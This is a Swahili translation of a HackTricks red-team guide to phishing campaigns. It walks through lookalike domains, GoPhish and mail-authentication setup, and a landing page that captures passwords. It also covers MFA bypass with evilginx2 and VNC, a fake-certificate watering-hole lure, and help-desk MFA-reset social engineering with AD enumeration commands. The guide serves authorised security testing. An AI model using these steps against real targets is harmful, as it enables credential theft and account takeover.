# <span class="translation-source-anchor" id="phishing-methodology"></span>Mbinu ya Hadaa kwa Barua Pepe

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="methodology"></span>Mbinu

1. Fanya upelelezi kuhusu mwathiriwa
   1. Chagua **kikoa cha mlengwa**.
   2. Fanya uchunguzi wa msingi wa wavuti kwa **kutafuta kurasa za kuingia** zinazotumiwa na mlengwa na **amua** ni ipi utakayo **iga**.
   3. Tumia **OSINT** kupata **barua pepe**.
2. Andaa mazingira
   1. **Nunua kikoa** utakachotumia kwa tathmini ya hadaa kwa barua pepe
   2. **Sanidi rekodi zinazohusiana na huduma ya barua pepe** (SPF, DMARC, DKIM, rDNS)
   3. Sanidi VPS kwa kutumia **gophish**
3. Andaa kampeni
   1. Andaa **kiolezo cha barua pepe**
   2. Andaa **ukurasa wa wavuti** wa kuiba vitambulisho vya kuingia
4. Anzisha kampeni!

## <span class="translation-source-anchor" id="generate-similar-domain-names-or-buy-a-trusted-domain"></span>Tengeneza majina ya vikoa yanayofanana au nunua kikoa kinachoaminika

### <span class="translation-source-anchor" id="domain-name-variation-techniques"></span>Mbinu za Kubadilisha Majina ya Vikoa

- **Neno muhimu**: Jina la kikoa **lina** **neno muhimu** la kikoa asili (kwa mfano, zelster.com-management.com).<sup>[[1]](#references)</sup>
- **Subdomain yenye kistari**: Badilisha **nukta kuwa kistari** katika subdomain (kwa mfano, www-zelster.com).
- **TLD mpya**: Tumia kikoa kilekile chenye **TLD mpya** (kwa mfano, zelster.org)
- **Herufi inayofanana**: **Hubadilisha** herufi moja katika jina la kikoa kwa **herufi zinazofanana kwa mwonekano** (kwa mfano, zelfser.com).


{{#ref}}
homograph-attacks.md
{{#endref}}
- **Ubadilishanaji wa nafasi:** **Hubadilisha nafasi za herufi mbili** ndani ya jina la kikoa (kwa mfano, zelsetr.com).
- **Umbo la umoja/wingi**: Huongeza au kuondoa “s” mwishoni mwa jina la kikoa (kwa mfano, zeltsers.com).
- **Kuacha herufi**: **Huondoa herufi moja** kutoka kwenye jina la kikoa (kwa mfano, zelser.com).
- **Kurudia:** **Hurudia herufi moja** katika jina la kikoa (kwa mfano, zeltsser.com).
- **Ubadilishaji**: Kama homoglyph lakini haujifichi sana. Hubadilisha herufi moja katika jina la kikoa, labda kwa herufi iliyo karibu na herufi ya awali kwenye kibodi (kwa mfano, zektser.com).
- **Kuweka kikoa kidogo**: Weka **nukta** ndani ya jina la kikoa (kwa mfano, ze.lster.com).
- **Kuingiza herufi**: **Huongeza herufi** kwenye jina la kikoa (kwa mfano, zerltser.com).
- **Nukta iliyokosekana**: Ongeza TLD kwenye jina la kikoa. (kwa mfano, zelstercom.com)

**Zana za Kiotomatiki**

- [**dnstwist**](https://github.com/elceef/dnstwist)
- [**urlcrazy**](https://github.com/urbanadventurer/urlcrazy)

**Tovuti**

- [https://dnstwist.it/](https://dnstwist.it)
- [https://dnstwister.report/](https://dnstwister.report)
- [https://www.internetmarketingninjas.com/tools/free-tools/domain-typo-generator/](https://www.internetmarketingninjas.com/tools/free-tools/domain-typo-generator/)

### <span class="translation-source-anchor" id="bitflipping"></span>Kubadilishwa kwa biti

Kuna **uwezekano kwamba baadhi ya biti zilizohifadhiwa au zinazowasilishwa zinaweza kubadilika zenyewe** kutokana na sababu mbalimbali kama vile miale ya jua, miale ya anga za juu, au hitilafu za maunzi.

Dhana hii **inapotumika kwenye maombi ya DNS**, inawezekana kwamba **kikoa kinachopokelewa na seva ya DNS** si sawa na kikoa kilichoombwa awali.

Kwa mfano, badiliko la biti moja katika kikoa "windows.com" linaweza kukibadilisha kuwa "windnws.com."

Wavamizi wanaweza **kunufaika na hili kwa kusajili vikoa vingi vilivyobadilishwa biti** vinavyofanana na kikoa cha mlengwa. Nia yao ni kuwaelekeza watumiaji halali kwenye miundombinu yao wenyewe.

Kwa maelezo zaidi, soma [https://www.bleepingcomputer.com/news/security/hijacking-traffic-to-microsoft-s-windowscom-with-bitflipping/](https://www.bleepingcomputer.com/news/security/hijacking-traffic-to-microsoft-s-windowscom-with-bitflipping/).<sup>[[10]](#references)[[11]](#references)</sup>

### <span class="translation-source-anchor" id="buy-a-trusted-domain"></span>Nunua kikoa kinachoaminika

Unaweza kutafuta [https://www.expireddomains.net/](https://www.expireddomains.net) kikoa kilichoisha muda wake ambacho unaweza kutumia.\
Ili kuhakikisha kwamba kikoa kilichoisha muda wake unachokusudia kununua **tayari kina SEO nzuri** , unaweza kutafuta jinsi kilivyoainishwa katika:

- [http://www.fortiguard.com/webfilter](http://www.fortiguard.com/webfilter)
- [https://urlfiltering.paloaltonetworks.com/query/](https://urlfiltering.paloaltonetworks.com/query/)

## <span class="translation-source-anchor" id="discovering-emails"></span>Kugundua Anwani za Barua Pepe

- [https://github.com/laramies/theHarvester](https://github.com/laramies/theHarvester) (bila malipo 100%)
- [https://phonebook.cz/](https://phonebook.cz) (bila malipo 100%)
- [https://maildb.io/](https://maildb.io)
- [https://hunter.io/](https://hunter.io)
- [https://anymailfinder.com/](https://anymailfinder.com)

Ili **kugundua anwani zaidi** za barua pepe zinazotumika au **kuthibitisha zile** ambazo tayari umegundua, unaweza kuangalia kama unaweza kuzilazimisha seva za SMTP za mlengwa kwa kutumia nguvu ghafi. [Jifunze jinsi ya kuthibitisha/kugundua anwani za barua pepe hapa](../../network-services-pentesting/pentesting-smtp/index.html#username-bruteforce-enumeration).\
Zaidi ya hayo, usisahau kwamba ikiwa watumiaji wanatumia **lango lolote la wavuti kufikia barua pepe zao**, unaweza kuangalia kama linaathiriwa na **jaribio la kulazimisha majina ya watumiaji kwa nguvu ghafi**, na kutumia udhaifu huo ikiwezekana.

## <span class="translation-source-anchor" id="configuring-gophish"></span>Kusanidi GoPhish

### <span class="translation-source-anchor" id="installation"></span>Usakinishaji

Unaweza kuipakua kutoka [https://github.com/gophish/gophish/releases/tag/v0.11.0](https://github.com/gophish/gophish/releases/tag/v0.11.0)

Pakua na uifungue ndani ya `/opt/gophish` kisha utekeleze `/opt/gophish/gophish`\
Katika matokeo, utapewa nenosiri la mtumiaji wa msimamizi kwenye porti 3333. Kwa hiyo, fikia porti hiyo na utumie taarifa hizo za kuingia kubadilisha nenosiri la msimamizi. Huenda ukahitaji kuelekeza porti hiyo kupitia handaki hadi kwenye kompyuta yako:

```bash
ssh -L 3333:127.0.0.1:3333 <user>@<ip>
```

### <span class="translation-source-anchor" id="configuration"></span>Usanidi

**Usanidi wa cheti cha TLS**

Kabla ya hatua hii, unapaswa kuwa **tayari umenunua kikoa** utakachotumia, na lazima kiwe **kimeelekezwa** kwenye **anwani ya IP ya VPS** unayosanidi **gophish**.

```bash
DOMAIN="<domain>"
wget https://dl.eff.org/certbot-auto
chmod +x certbot-auto
sudo apt install snapd
sudo snap install core
sudo snap refresh core
sudo apt-get remove certbot
sudo snap install --classic certbot
sudo ln -s /snap/bin/certbot /usr/bin/certbot
certbot certonly --standalone -d "$DOMAIN"
mkdir /opt/gophish/ssl_keys
cp "/etc/letsencrypt/live/$DOMAIN/privkey.pem" /opt/gophish/ssl_keys/key.pem
cp "/etc/letsencrypt/live/$DOMAIN/fullchain.pem" /opt/gophish/ssl_keys/key.crt​
```

**Usanidi wa barua pepe**

Anza kusakinisha: `apt-get install postfix`

Kisha ongeza kikoa kwenye faili zifuatazo:

- `/etc/postfix/virtual_domains`
- `/etc/postfix/transport`
- `/etc/postfix/virtual_regexp`

Pia badilisha vigezo hivi katika `/etc/postfix/main.cf`:

`myhostname = <domain>`\
`mydestination = $myhostname, <domain>, localhost.com, localhost`

Hatimaye, rekebisha faili **`/etc/hostname`** na **`/etc/mailname`** ziwe na jina la kikoa chako, kisha **washa upya VPS yako.**

Sasa, unda **rekodi ya DNS A** ya `mail.<domain>` inayoelekeza kwenye **anwani ya IP** ya VPS na rekodi ya **DNS MX** inayoelekeza kwenye `mail.<domain>`

Sasa, hebu tujaribu kutuma barua pepe:

```bash
apt install mailutils
echo "This is the body of the email" | mail -s "This is the subject line" test@email.com
```

**Usanidi wa Gophish**

Simamisha Gophish kisha tuisanidi.\
Rekebisha `/opt/gophish/config.json` kama ifuatavyo (zingatia matumizi ya https):

```bash
{
        "admin_server": {
                "listen_url": "127.0.0.1:3333",
                "use_tls": true,
                "cert_path": "gophish_admin.crt",
                "key_path": "gophish_admin.key"
        },
        "phish_server": {
                "listen_url": "0.0.0.0:443",
                "use_tls": true,
                "cert_path": "/opt/gophish/ssl_keys/key.crt",
                "key_path": "/opt/gophish/ssl_keys/key.pem"
        },
        "db_name": "sqlite3",
        "db_path": "gophish.db",
        "migrations_prefix": "db/db_",
        "contact_address": "",
        "logging": {
                "filename": "",
                "level": ""
        }
}
```

**Sanidi huduma ya Gophish**

Ili kuunda huduma ya Gophish ambayo inaweza kuwashwa kiotomatiki na kudhibitiwa kama huduma, unaweza kuunda faili `/etc/init.d/gophish` yenye maudhui yafuatayo:

```bash
#!/bin/bash
# /etc/init.d/gophish
# initialization file for stop/start of gophish application server
#
# chkconfig: - 64 36
# description: stops/starts gophish application server
# processname:gophish
# config:/opt/gophish/config.json
# From https://github.com/gophish/gophish/issues/586

# define script variables

processName=Gophish
process=gophish
appDirectory=/opt/gophish
logfile=/var/log/gophish/gophish.log
errfile=/var/log/gophish/gophish.error

start() {
    echo 'Starting '${processName}'...'
    cd ${appDirectory}
    nohup ./$process >>$logfile 2>>$errfile &
    sleep 1
}

stop() {
    echo 'Stopping '${processName}'...'
    pid=$(/bin/pidof ${process})
    kill ${pid}
    sleep 1
}

status() {
    pid=$(/bin/pidof ${process})
    if [["$pid" != ""| "$pid" != "" ]]; then
        echo ${processName}' is running...'
    else
        echo ${processName}' is not running...'
    fi
}

case $1 in
    start|stop|status) "$1" ;;
esac
```

Kamilisha usanidi wa huduma na uikague kwa kutekeleza:

```bash
mkdir /var/log/gophish
chmod +x /etc/init.d/gophish
update-rc.d gophish defaults
#Check the service
service gophish start
service gophish status
ss -l | grep "3333\|443"
service gophish stop
```

## <span class="translation-source-anchor" id="configuring-mail-server-and-domain"></span>Kusanidi seva ya barua pepe na kikoa

### <span class="translation-source-anchor" id="wait--be-legit"></span>Subiri na uwe halali

Kadiri kikoa kinavyokuwa cha zamani, ndivyo uwezekano wa kukamatwa kama barua taka unavyopungua. Kwa hiyo, unapaswa kusubiri muda mrefu iwezekanavyo (angalau wiki 1) kabla ya tathmini ya hadaa. Zaidi ya hayo, ukiweka ukurasa kuhusu sekta yenye sifa nzuri, sifa itakayopatikana itakuwa bora zaidi.

Kumbuka kwamba hata kama utahitaji kusubiri wiki moja, unaweza kumaliza kusanidi kila kitu sasa.

### <span class="translation-source-anchor" id="configure-reverse-dns-rdns-record"></span>Sanidi rekodi ya Reverse DNS (rDNS)

Weka rekodi ya rDNS (PTR) ambayo hutatua anwani ya IP ya VPS kuwa jina la kikoa.

### <span class="translation-source-anchor" id="sender-policy-framework-spf-record"></span>Rekodi ya Sender Policy Framework (SPF)

Lazima **usanidi rekodi ya SPF kwa kikoa kipya**. Ikiwa hujui rekodi ya SPF ni nini, [**soma ukurasa huu**](../../network-services-pentesting/pentesting-smtp/index.html#spf).

Unaweza kutumia [https://www.spfwizard.net/](https://www.spfwizard.net) kutengeneza sera yako ya SPF (tumia IP ya mashine ya VPS)

![Fomu ya Mchawi wa SPF ya kutengeneza rekodi ya SPF kwa kikoa cha kuhadaa](<../../images/image (1037).png>)

Haya ndiyo maudhui yanayopaswa kuwekwa kwenye rekodi ya TXT ya kikoa:

```bash
v=spf1 mx a ip4:ip.ip.ip.ip ?all
```

### <span class="translation-source-anchor" id="domain-based-message-authentication-reporting--conformance-dmarc-record"></span>Rekodi ya Uthibitishaji, Kuripoti na Ulinganifu wa Ujumbe unaotegemea Kikoa (DMARC)

Lazima **usanidi rekodi ya DMARC kwa kikoa kipya**. Ikiwa hujui rekodi ya DMARC ni nini, [**soma ukurasa huu**](../../network-services-pentesting/pentesting-smtp/index.html#dmarc).

Lazima uunde rekodi mpya ya DNS TXT inayoelekeza jina la seva pangishi `_dmarc.<domain>` yenye maudhui yafuatayo:

```bash
v=DMARC1; p=none
```

### <span class="translation-source-anchor" id="domainkeys-identified-mail-dkim"></span>Barua Iliyotambuliwa kwa kutumia DomainKeys (DKIM)

Lazima **usanidi DKIM kwa kikoa kipya**. Ikiwa hujui rekodi ya DKIM ni nini, [**soma ukurasa huu**](../../network-services-pentesting/pentesting-smtp/index.html#dkim).

Mafunzo haya yanategemea: [https://www.digitalocean.com/community/tutorials/how-to-install-and-configure-dkim-with-postfix-on-debian-wheezy](https://www.digitalocean.com/community/tutorials/how-to-install-and-configure-dkim-with-postfix-on-debian-wheezy).<sup>[[5]](#references)</sup>

> [!TIP]
> Unahitaji kuunganisha thamani zote mbili za B64 zinazozalishwa na ufunguo wa DKIM:
>
> ```
> v=DKIM1; h=sha256; k=rsa; p=MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEA0wPibdqPtzYk81njjQCrChIcHzxOp8a1wjbsoNtka2X9QXCZs+iXkvw++QsWDtdYu3q0Ofnr0Yd/TmG/Y2bBGoEgeE+YTUG2aEgw8Xx42NLJq2D1pB2lRQPW4IxefROnXu5HfKSm7dyzML1gZ1U0pR5X4IZCH0wOPhIq326QjxJZm79E1nTh3xj" "Y9N/Dt3+fVnIbMupzXE216TdFuifKM6Tl6O/axNsbswMS1TH812euno8xRpsdXJzFlB9q3VbMkVWig4P538mHolGzudEBg563vv66U8D7uuzGYxYT4WS8NVm3QBMg0QKPWZaKp+bADLkOSB9J2nUpk4Aj9KB5swIDAQAB
> ```

### <span class="translation-source-anchor" id="test-your-email-configuration-score"></span>Jaribu alama ya usanidi wako wa barua pepe

Unaweza kufanya hivyo kwa kutumia [https://www.mail-tester.com/](https://www.mail-tester.com)\
Fungua tu ukurasa huo na utume barua pepe kwa anwani watakayokupa:

```bash
echo "This is the body of the email" | mail -s "This is the subject line" test-iimosa79z@srv1.mail-tester.com
```

Unaweza pia **kukagua usanidi wa barua pepe yako** kwa kutuma barua pepe kwa `check-auth@verifier.port25.com` na **kusoma jibu** (kwa hili utahitaji **kufungua** mlango wa **25** na kuona jibu kwenye faili ya _/var/mail/root_ ikiwa utatuma barua pepe hiyo ukiwa root).\
Hakikisha umepita majaribio yote:

```bash
==========================================================
Summary of Results
==========================================================
SPF check:          pass
DomainKeys check:   neutral
DKIM check:         pass
Sender-ID check:    pass
SpamAssassin check: ham
```

Unaweza pia kutuma **ujumbe kwenye akaunti ya Gmail unayoidhibiti**, kisha uangalie **vichwa vya barua pepe** kwenye kikasha chako cha Gmail. `dkim=pass` inapaswa kuwepo kwenye sehemu ya kichwa ya `Authentication-Results`.

```
Authentication-Results: mx.google.com;
       spf=pass (google.com: domain of contact@example.com designates --- as permitted sender) smtp.mail=contact@example.com;
       dkim=pass header.i=@example.com;
```

### <span class="translation-source-anchor" id="removing-from-spamhouse-blacklist"></span>Kuondolewa kwenye orodha nyeusi ya Spamhouse

Ukurasa wa [www.mail-tester.com](https://www.mail-tester.com) unaweza kukuambia ikiwa kikoa chako kimezuiwa na Spamhouse. Unaweza kuomba kikoa/IP yako iondolewe hapa: ​[https://www.spamhaus.org/lookup/](https://www.spamhaus.org/lookup/)

### <span class="translation-source-anchor" id="removing-from-microsoft-blacklist"></span>Kuondolewa kwenye orodha nyeusi ya Microsoft

​​Unaweza kuomba kikoa/IP yako iondolewe kwenye [https://sender.office.com/](https://sender.office.com).

## <span class="translation-source-anchor" id="create--launch-gophish-campaign"></span>Unda na uzindue kampeni ya GoPhish

### <span class="translation-source-anchor" id="sending-profile"></span>Wasifu wa kutuma

- Weka **jina la kutambua** wasifu wa mtumaji
- Amua ni akaunti gani utakayotumia kutuma barua pepe za kuhadaa. Mapendekezo: _noreply, support, servicedesk, salesforce..._
- Unaweza kuacha jina la mtumiaji na nenosiri wazi, lakini hakikisha umechagua Ignore Certificate Errors

![Unda na Uzindue Kampeni ya GoPhish - Wasifu wa Kutuma: Unaweza kuacha jina la mtumiaji na nenosiri wazi, lakini hakikisha umechagua Ignore Certificate Errors](<../../images/image (253) (1) (2) (1) (1) (2) (2) (3) (3) (5) (3) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (10) (15) (2).png>)

> [!TIP]
> Inapendekezwa kutumia kipengele cha "**Send Test Email**" ili kupima kama kila kitu kinafanya kazi.\
> Ningependekeza **utume barua pepe za majaribio kwenye anwani za barua pepe za 10min** ili kuepuka kuingizwa kwenye orodha isiyoruhusiwa unapofanya majaribio.

### <span class="translation-source-anchor" id="email-template"></span>Kiolezo cha Barua Pepe

- Weka **jina la kutambua** kiolezo
- Kisha andika **mada** (usiandike kitu cha ajabu, andika tu kitu ambacho ungetarajia kusoma kwenye barua pepe ya kawaida)
- Hakikisha umechagua "**Add Tracking Image**"
- Andika **kiolezo cha barua pepe** (unaweza kutumia vigeu kama kwenye mfano ufuatao):

```html
<html>
<head>
    <title></title>
</head>
<body>
<p class="MsoNormal"><span style="font-size:10.0pt;font-family:&quot;Verdana&quot;,sans-serif;color:black">Dear {{.FirstName}} {{.LastName}},</span></p>
<br />
Note: We require all user to login an a very suspicios page before the end of the week, thanks!<br />
<br />
Regards,</span></p>

WRITE HERE SOME SIGNATURE OF SOMEONE FROM THE COMPANY

<p>{{.Tracker}}</p>
</body>
</html>
```

Kumbuka kwamba **ili kuongeza uaminifu wa barua pepe**, inapendekezwa kutumia sahihi kutoka kwenye barua pepe ya mteja. Mapendekezo:

- Tuma barua pepe kwa **anwani isiyokuwepo** na uangalie kama jibu lina sahihi yoyote.
- Tafuta **barua pepe za umma** kama info@ex.com au press@ex.com au public@ex.com, kisha uzitumie barua pepe na usubiri jibu.
- Jaribu kuwasiliana na **baadhi ya anwani halali za barua pepe zilizogunduliwa** na usubiri jibu

![Wasifu wa Kutuma - Kiolezo cha Barua Pepe: Jaribu kuwasiliana na baadhi ya anwani halali za barua pepe zilizogunduliwa na usubiri jibu](<../../images/image (80).png>)

> [!TIP]
> Kiolezo cha Barua Pepe pia hukuruhusu **kuambatisha faili za kutuma**. Ikiwa ungependa pia kuiba changamoto za NTLM kwa kutumia faili/hati zilizoundwa mahususi, [soma ukurasa huu](../../windows-hardening/ntlm/places-to-steal-ntlm-creds.md).

### <span class="translation-source-anchor" id="landing-page"></span>Ukurasa wa Kutua

- Andika **jina**
- **Andika msimbo wa HTML** wa ukurasa wa wavuti. Kumbuka kwamba unaweza **kuagiza** kurasa za wavuti.
- Chagua **Capture Submitted Data** na **Capture Passwords**
- Weka **uelekezaji upya**

![Kiolezo cha Barua Pepe - Ukurasa wa Kutua: Chagua Capture Submitted Data na Capture Passwords](<../../images/image (826).png>)

> [!TIP]
> Kwa kawaida utahitaji kurekebisha msimbo wa HTML wa ukurasa na kufanya majaribio ndani ya mazingira ya ndani (labda ukitumia seva ya Apache) **hadi utakaporidhika na matokeo.** Kisha, andika msimbo huo wa HTML kwenye kisanduku.\
> Kumbuka kwamba ikiwa unahitaji **kutumia baadhi ya rasilimali tuli** za HTML (labda kurasa za CSS na JS), unaweza kuzihifadhi kwenye _**/opt/gophish/static/endpoint**_ kisha uzifikie kupitia _**/static/\<filename>**_

> [!TIP]
> Kwa uelekezaji upya, unaweza **kuwaelekeza watumiaji kwenye ukurasa mkuu halali wa tovuti** wa mwathiriwa, au kuwaelekeza kwenye _/static/migration.html_ kwa mfano, weka **gurudumu linalozunguka (**[**https://loading.io/**](https://loading.io)**) kwa sekunde 5 kisha uonyeshe kuwa mchakato umefaulu**.

### <span class="translation-source-anchor" id="users--groups"></span>Watumiaji na Vikundi

- Weka jina
- **Ingiza data** (kumbuka kwamba ili kutumia kiolezo cha mfano unahitaji jina la kwanza, jina la ukoo na anwani ya barua pepe ya kila mtumiaji)

![Ukurasa wa Kutua - Watumiaji na Vikundi: Ingiza data (kumbuka kwamba ili kutumia kiolezo cha mfano unahitaji jina la kwanza, jina la ukoo na anwani ya barua pepe ya kila mtumiaji)](<../../images/image (163).png>)

### <span class="translation-source-anchor" id="campaign"></span>Kampeni

Hatimaye, unda kampeni kwa kuchagua jina, kiolezo cha barua pepe, ukurasa wa kutua, URL, wasifu wa kutuma na kikundi. Kumbuka kwamba URL ndiyo kiungo kitakachotumwa kwa waathiriwa

Kumbuka kwamba **Wasifu wa Kutuma hukuruhusu kutuma barua pepe ya majaribio ili kuona jinsi barua pepe ya mwisho ya hadaa itakavyoonekana**:

![Watumiaji na Vikundi - Kampeni: Kumbuka kwamba Wasifu wa Kutuma hukuruhusu kutuma barua pepe ya majaribio ili kuona jinsi barua pepe ya mwisho ya hadaa itakavyoonekana](<../../images/image (192).png>)

Kila kitu kikiwa tayari, zindua tu kampeni!

## <span class="translation-source-anchor" id="website-cloning"></span>Uundaji Nakala wa Tovuti

Ikiwa kwa sababu yoyote unataka kuunda nakala ya tovuti, angalia ukurasa ufuatao:


{{#ref}}
clone-a-website.md
{{#endref}}

## <span class="translation-source-anchor" id="c2-gated-certificate-repair-lure-on-a-compromised-site"></span>Chambo cha kurekebisha cheti kinachodhibitiwa na C2 kwenye tovuti iliyoathiriwa

JavaScript iliyoingizwa kwenye tovuti halali inaweza kuzuia chambo cha shimo la maji kwa wageni wanaotumia Windows na seva pangishi iliyokusudiwa, kisha kuwasiliana na kituo cha opereta kabla ya kubadilisha ukurasa. Katika mtiririko mmoja ulioonekana, `GET /image-check?t=<datetime>` uliwezesha seva kuchagua wageni kwa IP na eneo la kijiografia: **HTTP 200 ilihifadhi ukurasa halisi**, ilhali kutopokea jibu kulisababisha onyo bandia la cheti cha Chrome lililowekwa katika lugha ya eneo kuchukua nafasi yake. Huu ni ubadilishaji wa ukurasa unaofanywa upande wa mteja, si hitilafu ya TLS ya kivinjari; tawi la C2 lisilopatikana ndilo chambo, kwa hiyo ukaguzi unaposhindwa ukurasa hauachwi bila kubadilishwa.<sup>[[16]](#references)</sup>

Kitufe cha onyo cha **Sakinisha cheti** kilituma `POST /report-url` kikiwa na JSON yenye `window.location.href` na kuanzisha upakuaji wa MSI. Bado ilimbidi mtumiaji kuendesha kisakinishi. Baada ya kutekelezwa, mlango wa nyuma ulituma `/register-ip`; seva ingeweza kisha kurudisha jibu la ukurasa wa kawaida kwenye ziara zilizofuata za seva pangishi hiyo. Maombi hayo matatu hutofautisha uteuzi wa mgeni, kubofya na utekelezaji; upakuaji pekee hauthibitishi kwamba kisakinishi kiliendeshwa.<sup>[[16]](#references)</sup>

## <span class="translation-source-anchor" id="backdoored-documents--files"></span>Nyaraka na Faili Zenye Milango ya Nyuma

Katika baadhi ya tathmini za hadaa (hasa kwa Timu Nyekundu) utataka pia **kutuma faili zilizo na aina fulani ya mlango wa nyuma** (labda C2 au kitu kitakachochochea uthibitishaji).\
Angalia ukurasa ufuatao kwa mifano:


{{#ref}}
phishing-documents.md
{{#endref}}

## <span class="translation-source-anchor" id="phishing-mfa"></span>Hadaa ya MFA

### <span class="translation-source-anchor" id="via-proxy-mitm"></span>Kupitia Wakala wa MitM

Shambulio lililotangulia ni la werevu sana kwa kuwa unajifanya kuwa tovuti halisi na kukusanya maelezo yaliyoingizwa na mtumiaji. Kwa bahati mbaya, ikiwa mtumiaji hajaingiza nenosiri sahihi au ikiwa programu uliyoiga imesanidiwa kutumia 2FA, **maelezo haya hayatakuwezesha kujifanya mtumiaji aliyedanganywa**.

Hapa ndipo zana kama vile [**evilginx2**](https://github.com/kgretzky/evilginx2), [**CredSniper**](https://github.com/ustayready/CredSniper) na [**muraena**](https://github.com/muraenateam/muraena) zinafaa. Zana hii itakuwezesha kufanya shambulio linalofanana na MitM. Kimsingi, shambulio hilo hufanya kazi kwa njia ifuatayo:

1. Unajifanya kuwa fomu ya **kuingia** ya ukurasa halisi.
2. Mtumiaji **hutuma** **kitambulisho chake** kwenye ukurasa wako bandia, kisha zana hutuma kitambulisho hicho kwenye ukurasa halisi wa wavuti, **ikiangalia kama kitambulisho hicho kinafanya kazi**.
3. Ikiwa akaunti imesanidiwa kutumia **2FA**, ukurasa wa MitM utaomba msimbo huo, na mara tu **mtumiaji anapouingiza** , zana itautuma kwenye ukurasa halisi wa wavuti.
4. Mtumiaji akishaingia, wewe (kama mshambulizi) utakuwa **umenasa kitambulisho, 2FA, kidakuzi na taarifa yoyote** kutoka kwa kila mwingiliano wako huku zana ikiendesha shambulio la MitM.

### <span class="translation-source-anchor" id="via-vnc"></span>Kupitia VNC

Vipi kama badala ya **kumtuma mwathiriwa kwenye ukurasa hasidi** unaofanana na ukurasa wa awali, ungemtuma kwenye **kipindi cha VNC chenye kivinjari kilichounganishwa na ukurasa halisi wa wavuti**? Utaweza kuona anachofanya, kuiba nenosiri, MFA aliyotumia, vidakuzi...\
Unaweza kufanya hivi kwa kutumia [**EvilnVNC**](https://github.com/JoelGMSec/EvilnoVNC).<sup>[[3]](#references)[[4]](#references)</sup>

## <span class="translation-source-anchor" id="detecting-the-detection"></span>Kutambua kuwa umetambuliwa

Ni wazi kuwa mojawapo ya njia bora za kujua kama umenaswa ni **kutafuta kikoa chako kwenye orodha zisizoruhusiwa**. Kikionekana kwenye orodha, basi kwa namna fulani kikoa chako kilitambuliwa kuwa cha kutiliwa shaka.\
Njia moja rahisi ya kuangalia kama kikoa chako kiko kwenye orodha yoyote isiyoruhusiwa ni kutumia [https://malwareworld.com/](https://malwareworld.com)

Hata hivyo, kuna njia nyingine za kujua kama mwathiriwa **anatafuta kwa bidii shughuli za hadaa zinazotiliwa shaka mtandaoni** , kama ilivyoelezwa katika:


{{#ref}}
detecting-phising.md
{{#endref}}

Unaweza **kununua kikoa chenye jina linalofanana sana** na kikoa cha mwathiriwa **na/au kutengeneza cheti** cha **kikoa kidogo** cha kikoa unachodhibiti **chenye** **neno kuu** la kikoa cha mwathiriwa. Ikiwa **mwathiriwa** atafanya aina yoyote ya **mawasiliano ya DNS au HTTP** na hivyo, utajua kwamba **anatafuta kikamilifu** vikoa vinavyotiliwa shaka, na utahitaji kuwa mwangalifu sana ili usigunduliwe.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="evaluate-the-phishing"></span>Tathmini hadaa

Tumia [**Phishious** ](https://github.com/Rices/Phishious)kutathmini kama barua pepe yako itaishia kwenye folda ya barua taka au itazuiwa au kufanikiwa.

## <span class="translation-source-anchor" id="high-touch-identity-compromise-help-desk-mfa-reset"></span>Kuvunja Usalama wa Utambulisho kwa Mgusano wa Karibu (Kuweka Upya MFA kupitia Dawati la Usaidizi)

Vikundi vya kisasa vya uvamizi vinazidi kuruka kabisa mitego ya barua pepe na **kulenga moja kwa moja taratibu za dawati la huduma / urejeshaji wa utambulisho** ili kushinda MFA.  Shambulio hili hutumia kikamilifu rasilimali zilizopo: opereta akishamiliki vitambulisho halali, hujipanua kwa kutumia zana za usimamizi zilizojengewa ndani – hakuna programu hasidi inayohitajika.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="attack-flow"></span>Mtiririko wa shambulio
1. Fanya upelelezi kuhusu mwathiriwa 
   * Kusanya maelezo ya kibinafsi na ya kampuni kutoka LinkedIn, uvujaji wa data, GitHub ya umma, n.k.  
   * Tambua utambulisho wenye thamani kubwa (watendaji wakuu, TEHAMA, fedha) na uchunguze **utaratibu kamili wa dawati la usaidizi** wa kuweka upya nenosiri / MFA.
2. Uhandisi-jamii wa wakati halisi  
   * Piga simu, tumia Teams au tuma ujumbe kwa dawati la usaidizi huku ukijifanya mlengwa (mara nyingi kwa kutumia **kitambulisho bandia cha mpigaji simu** au **sauti iliyonakiliwa**).  
   * Toa taarifa binafsi zilizokusanywa awali ili kufaulu uthibitishaji unaotegemea maarifa.  
   * Mshawishi mhudumu **aweke upya siri ya MFA** au atekeleze **uhamishaji wa SIM** kwenye nambari ya simu ya mkononi iliyosajiliwa.
3. Hatua za mara moja baada ya kupata ufikiaji (≤dakika 60 katika matukio halisi)  
   * Anzisha kituo cha kujipenyeza kupitia lango lolote la wavuti la SSO.  
   * Chunguza AD / AzureAD kwa kutumia zana zilizojengewa ndani (hakuna faili za programu zinazowekwa):
     ```powershell
     # list directory groups & privileged roles
     Get-ADGroup -Filter * -Properties Members | ?{$_.Members -match $env:USERNAME}

     # AzureAD / Graph – list directory roles
     Get-MgDirectoryRole | ft DisplayName,Id

     # Enumerate devices the account can login to
     Get-MgUserRegisteredDevice -UserId <user@corp.local>
     ```
   * Mwendo wa pembeni kwa kutumia **WMI**, **PsExec**, au mawakala halali wa **RMM** ambao tayari wameidhinishwa katika mazingira.

### <span class="translation-source-anchor" id="detection--mitigation"></span>Ugunduzi na Upunguzaji wa Hatari
* Chukulia urejeshaji wa utambulisho unaofanywa na dawati la usaidizi kuwa **operesheni yenye upendeleo wa juu** – hitaji uthibitishaji wa ziada na idhini ya meneja.
* Tekeleza kanuni za **Ugunduzi na Majibu kwa Vitisho vya Utambulisho (ITDR)** / **UEBA** zinazotoa tahadhari kuhusu:  
  * Mbinu ya MFA imebadilishwa + uthibitishaji kutoka kifaa / eneo jipya.  
  * Kuongezwa kwa upendeleo wa juu mara moja kwa utambulisho huo huo (mtumiaji-→-msimamizi).  
* Rekodi simu za dawati la usaidizi na utekeleze **kupiga tena nambari ambayo tayari imesajiliwa** kabla ya kuweka upya chochote.
* Tekeleza **Ufikiaji wa Wakati Unaohitajika (JIT) / Ufikiaji wa Upendeleo wa Juu** ili akaunti zilizowekwa upya zisirithi **moja kwa moja** tokeni zenye upendeleo wa juu.

---

